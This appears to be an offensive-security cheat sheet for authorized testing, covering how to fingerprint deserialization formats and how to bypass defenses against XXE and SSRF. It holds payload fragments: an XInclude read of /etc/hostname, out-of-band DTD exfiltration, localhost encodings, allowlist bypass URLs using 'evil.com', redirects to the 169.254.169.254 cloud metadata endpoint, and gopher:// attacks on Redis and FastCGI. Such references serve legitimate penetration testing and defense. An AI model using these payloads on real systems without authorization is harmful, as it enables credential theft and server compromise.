# Deserialization, XXE & SSRF Bypass Chains

## 1. Deserialization Identification & Non-Destructive Probing

Always fingerprint the serialized wire format BEFORE launching exploit chains:
- **Java ObjectInputStream**: `rO0AB` (base64) or `AC ED 00 05` (hex), gzipped `H4sI...` + `AC ED`. Verify harmless DNS/URLDNS probe (`ysoserial URLDNS` -> OOB host from `oast_token`) first!
- **Java JSON / Jackson / Fastjson**: Look for `@class`, `@type`, `["com.sun...", ...]`. Test safe `Inet4Address` / `URL` DNS OOB oracle before heavier JNDI/JdbcRowSetImpl gadgets.
- **PHP `serialize()`**: `O:<len>:"Class":...`, or **Phar (`phar://`)** triggered through ANY file operation (`file_exists`, `filesize`, `is_dir`, `getimagesize`, `fopen`)! Remember filter chains (`php://filter/convert.iconv...`) can turn arbitrary `require`/`file_get_contents` into Oracle or RCE without even needing a writable upload!
- **.NET**: ViewState `__VIEWSTATE` (check if MAC disabled or weak/leaked `machineKey`), `BinaryFormatter` (`AAEAAAD/////AQAAAAAAAAAMAgAAA`), `Json.NET TypeNameHandling` (`$type`), `LosFormatter`, `SoapFormatter`.
- **Python / Ruby / Node**: Pickle opcodes `gASV...` / `(dp0`, PyYAML `!!python/object/apply:...`, Ruby Marshal `\x04\x08`, `node-serialize` `_$$ND_FUNC$$_`.

## 2. XXE Bypass Playbook

When `<!DOCTYPE` or `SYSTEM` is blocked or no output returns:
- **Blind Out-of-Band DTD**: Inject external parameter entity `%dtd;` hosted on OAST listener (`oast_token`) returning `%all;` exfil entity.
- **Error-Based Local DTD Pivot**: Reuse pre-installed OS/framework `.dtd` files (`/usr/share/yelp/dtd/docbookx.dtd`, `/usr/share/xml/fontconfig/fonts.dtd`, Java `properties.dtd`) when outbound egress is blocked!
- **UTF-16 / EBCDIC Charset Encoding**: Convert XML payload to UTF-16BE (`\xfe\xff...`) so ASCII/UTF-8 regex WAF misses `<` and `ENTITY` while XML parser auto-detects BOM!
- **XInclude & Non-XML Upload Carriers**: Inject `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/hostname"/>` inside SOAP/body fragments where DOCTYPE is disallowed; test SVG (`image/svg+xml`), DOCX/XLSX (`[Content_Types].xml`), SAML assertions, and PDF/XFA parsers.

## 3. SSRF Filter Bypass & Chain Escalation

| Defense | Bypass Techniques |
|---|---|
| `127.0.0.1` / `localhost` blocklist | `http://127.1`, `http://0.0.0.0`, `http://0`, `http://[::]`, `http://[::1]`, `http://2130706433` (decimal), `http://0x7f000001`, `http://0177.0.0.1`, `http://[::ffff:127.0.0.1]`, `http://localtest.me` |
| Host allowlist parser differential | `https://allowed.com@evil.com/`, `https://evil.com#@allowed.com/`, `https://allowed.com.evil.com/`, URL parser confusion (`urllib` vs `curl` vs Go `net/url` vs Node `WHATWG`) |
| Redirect check bypass | Point to authorized OAST/controlled URL issuing `307 Temporary Redirect` / `302` to `http://169.254.169.254/latest/meta-data/` |
| DNS TOCTOU / Rebinding | Short-TTL domain flipping from public IP on validate check to `127.0.0.1` / `169.254.169.254` on fetch |
| Protocol Escalation | `gopher://` against Redis (`SET`/Lua/config), Memcached, FastCGI (`9000`), MySQL/Postgres unauth, SMTP; `dict://`; `file://` |
| Cloud Metadata Hardening | For IMDSv2: check if SSRF allows arbitrary `PUT` + `X-aws-ec2-metadata-token-ttl-seconds`, OR pivot via ECS `169.254.170.2`, GCP `Metadata-Flavor: Google`, Azure `Metadata: true` |
